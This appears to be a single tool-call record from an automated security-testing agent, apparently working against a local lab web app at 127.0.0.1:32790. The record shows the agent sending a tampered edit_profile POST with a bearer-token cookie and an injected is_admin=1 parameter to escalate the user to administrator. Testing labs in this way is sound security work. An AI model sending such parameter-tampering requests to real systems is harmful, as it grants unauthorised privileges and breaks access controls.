# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造畸形载荷将 is_admin 参数覆写为 1 并发包验证。

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 OK with updated profile info or success message showing Admin role","directly_call_identifier":"post_tampered_edit_profile_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzkxNjM4OTkzfQ.R9iSZ7VHTEmLPROCoJG2OF1aB_oF73DVWLXlWAprTsk\"","method":"POST","post-params":"name=demo\u0026is_admin=1","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/edit_profile/1"},"human_readable_thought":"构造畸形载荷将 is_admin 参数覆写为 1 并发包验证。","identifier":"tamper_is_admin_to_exploit_idor","server_name":"127.0.0.1:32790","tool_require_payload":""}
```

